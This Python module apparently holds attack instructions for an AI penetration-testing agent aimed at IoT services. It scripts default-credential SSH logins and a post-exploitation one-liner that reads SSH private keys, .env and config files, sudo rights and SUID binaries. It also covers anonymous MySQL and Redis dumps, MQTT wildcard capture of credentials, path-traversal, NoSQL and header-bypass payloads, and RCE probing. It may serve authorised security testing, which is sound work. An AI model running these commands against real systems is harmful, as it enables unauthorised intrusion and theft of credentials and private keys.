"""Service-specific verification instructions."""


_MQTT_WEBSOCKET_INSTRUCTIONS = (
    "MQTT over WebSocket requires the dedicated read-only mqtt_ws_listen probe "
    "against the exact IP, port, HTTP path, and MQTT topic. It must observe a "
    "real MQTTv3.1.1 CONNECT/CONNACK, SUBSCRIBE/SUBACK, and at least one "
    "matching received PUBLISH. For network_exposure only, the historical "
    "HTTP 101 handshake remains valid transport-only proof; HTTP 101 alone "
    "does not prove an MQTT application claim. HTTP 200, plain TCP, a wrong "
    "path/topic, an auth-required response, or empty output is not proof. "
    "Call only with ip=literal, port, path, topic, count=1, timeout=8. "
    "Do not use mqtt_listen: it is MQTT/TCP only. This probe is anonymous and "
    "read-only; it never tests credentials, publishes, or grants access/pivot "
    "credit from a subscription alone."
)


EXPLOIT_INSTRUCTIONS: dict[str, dict[str, str]] = {
    "credentials": {
        "ssh": (
            "Test default credentials on this service.\n"
            "For SSH (port 22) — try these pairs in order, stop at FIRST successful login:\n"
            "  1. ssh_login(\"sshpass -p admin ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa -o Ciphers=+aes128-cbc,aes192-cbc,aes256-cbc admin@{ip} 'id'\")\n"
            "  2. ssh_login(\"sshpass -p root ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa -o Ciphers=+aes128-cbc,aes192-cbc,aes256-cbc root@{ip} 'id'\")\n"
            "  3. ssh_login(\"sshpass -p ubnt ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa -o Ciphers=+aes128-cbc,aes192-cbc,aes256-cbc ubnt@{ip} 'id'\")\n"
            "  4. ssh_login(\"sshpass -p raspberry ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa -o Ciphers=+aes128-cbc,aes192-cbc,aes256-cbc pi@{ip} 'id'\")\n\n"
            "If ANY login succeeds (return_code=0), run a SINGLE post-exploitation command:\n"
            "  ssh_login(\"sshpass -p PASSWORD ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o KexAlgorithms=+diffie-hellman-group14-sha1 -o HostKeyAlgorithms=+ssh-rsa -o Ciphers=+aes128-cbc,aes192-cbc,aes256-cbc USER@{ip} 'echo === IDENTITY === && id && echo === CREDENTIALS === && (cat /etc/iot/config.json 2>/dev/null || echo no-config) && (cat /home/*/.env 2>/dev/null || echo no-env) && echo === SSH_KEYS === && (ls -la ~/.ssh/ 2>/dev/null && cat ~/.ssh/id_rsa 2>/dev/null || echo no-ssh-keys) && echo === NETWORK === && (ip addr show 2>/dev/null || ifconfig 2>/dev/null) && echo === PRIVESC === && (sudo -l 2>/dev/null || echo no-sudo) && (find / -perm -4000 -type f 2>/dev/null | head -5 || echo no-suid)'\")\n"
        ),
        "mysql": (
            "Test default credentials on this service.\n"
            "For MySQL/MariaDB (port 3306) — try root with empty password and skip only certificate validation:\n"
            "  mysql_query(host=\"{ip}\", user=\"root\", query=\"SHOW DATABASES; SELECT * FROM information_schema.tables LIMIT 5;\", skip_ssl=true)\n"
            "Report ALL data retrieved in data_extracted field.\n"
        ),
        "mqtt": (
            "Test default credentials on this service.\n"
            "For MQTT (port 1883) — test weak credentials (use Phase 3 evidence for hints):\n"
            "  mqtt_listen(broker=\"{ip}\", topic=\"#\", count=5, timeout=5, username=\"test\", password=\"test\")\n"
            "  If that fails (return_code=5), try: username=\"admin\", password=\"admin\"\n"
            "  If that fails, try: username=\"mqtt\", password=\"mqtt\"\n"
        ),
        "snmp": (
            "Test default credentials on this service.\n"
            "For SNMP (port 161) — run the required read-only public-community probe:\n"
            "  udp_send(host=\"{ip}\", port=161, payload=\"302402010004067075626c6963a017020101020100300c300a06082b060102010101010500\", encoding=\"hex\", timeout=5)\n"
        ),
        "redis": (
            "Test default credentials on this service.\n"
            "For Redis (port 6379) — Redis rarely has credentials by default:\n"
            "  redis_cmd(host=\"{ip}\", command=\"KEYS *\")\n"
            "  If that works, extract sensitive keys: redis_cmd(host=\"{ip}\", command=\"GET config:db_password\")\n"
        ),
        "default": "Test default credentials on this service. Use appropriate tools based on the Phase 3 evidence.\n"
    },
    "data_access": {
        "mqtt": "For MQTT no_auth (port 1883): mqtt_listen(broker=\"{ip}\", topic=\"#\", count=10, timeout=8) — capture messages, extract credentials/keys\n",
        "http": (
            "For HTTP(S) data_exposure: http_get(URL) using URLs from Phase 3 evidence and the declared origin {url}. Preserve its scheme and port. Start with the affected URL in the verification requirement.\n"
            "For HTTP path traversal on file/download routes (?file=, ?path=, /files/): probe bounded read-only traversal such as ?file=../../etc/passwd or /files/..%2f..%2fetc%2fpasswd.\n"
            "For HTTP directory_listing: fetch the affected directory first, then relevant listed files on the same origin.\n"
            "For HTTP broken_access_control on POST login/auth endpoints: test http_request POST with JSON operator/bypass payloads such as {\"password\":{\"$ne\":null}}; for IDOR/cross-tenant/admin routes, probe with the documented token header; for reverse-proxy 403/401 routes, test X-Original-URL, X-Rewrite-URL, X-Forwarded-For: 127.0.0.1, or normalized paths (//admin, /..;/admin).\n"
            "For HTTP privilege_escalation: test role/privilege override via headers (X-Role: admin, X-User-Role: admin) or http_request POST/PUT/PATCH with {\"role\":\"admin\"} / {\"is_admin\":true}.\n"
            "If the URL from evidence returns 404, mark the Phase 4 attempt as FAILED and preserve the 404 as evidence."
        ),
        "telnet": "For Telnet (port 23): telnet_connect(host=\"{ip}\", port=23, timeout=3) — require received bytes; a connection or timeout alone is inconclusive\n",
        "mysql": "For MySQL/MariaDB (port 3306): mysql_query(host=\"{ip}\", user=\"root\", query=\"SHOW DATABASES;\", skip_ssl=true) — show data\n",
        "ftp": "For FTP (port 21): ftp_list(\"ftp://{ip}/\") then ftp_list(\"ftp://{ip}/config/\") — show files\n",
        "redis": "For Redis (port 6379): redis_cmd(host=\"{ip}\", command=\"KEYS *\") then redis_cmd(host=\"{ip}\", command=\"GET config:db_password\") — dump sensitive keys\n",
        "nodered": "For Node-RED (port 1880): http_get(\"http://{ip}:1880/admin\") then http_get(\"http://{ip}:1880/flows\") — confirm unauthenticated access\n",
        "coap": "For CoAP (port 5683): use the required bounded udp_send GET probe with encoding=hex and timeout=5; a response proves unauthenticated UDP access.\n",
        "default": "Access the service and retrieve actual data to prove impact. Use the tool that matches the service in evidence. If the tested URL returns 404, mark the Phase 4 attempt as FAILED and preserve the 404 as evidence."
    },
    "injection": {
        "http": (
            "Attempt code execution or unauthorized upload/firmware access.\n"
            "Use the declared HTTP(S) origin {url}, preserving its scheme and port, and the affected endpoint in the verification requirement.\n"
            "For file upload: inspect the upload endpoint identified in Phase 3 evidence to check for uploaded files.\n"
            "For firmware update without signature: if curl_headers on /firmware/ shows an Index of with firmware files and no .sig/.asc/.sha256/.sha512 sidecar, report insecure_update HIGH; if /update accepts an update request, confirm it with the required http_request POST with a non-empty probe body.\n"
            "For web API RCE: inspect the affected API endpoint, then check whether the required POST returns command-execution evidence.\n"
            "Report what is accessible and whether code execution is possible."
        ),
        "nodered": (
            "Attempt code execution or unauthorized upload/firmware access.\n"
            "For Node-RED RCE (nodered_server, port 1880): http_get(\"http://{ip}:1880/flows\") to access flow definitions\n"
            "Report what is accessible and whether code execution is possible."
        ),
        "default": "Attempt code execution or unauthorized upload/firmware access. Report what is accessible and whether code execution is possible."
    }
}


# The evaluator normalises all of these spellings to MQTT-WS. Keep the same
# transport-only contract in every Phase 4 category and for every profile.
for _mqtt_ws_alias in (
    "mqtt-ws", "mqtt_websocket", "mqtt-websocket", "mqttws", "websocket", "ws",
):
    for _category_instructions in EXPLOIT_INSTRUCTIONS.values():
        _category_instructions[_mqtt_ws_alias] = _MQTT_WEBSOCKET_INSTRUCTIONS
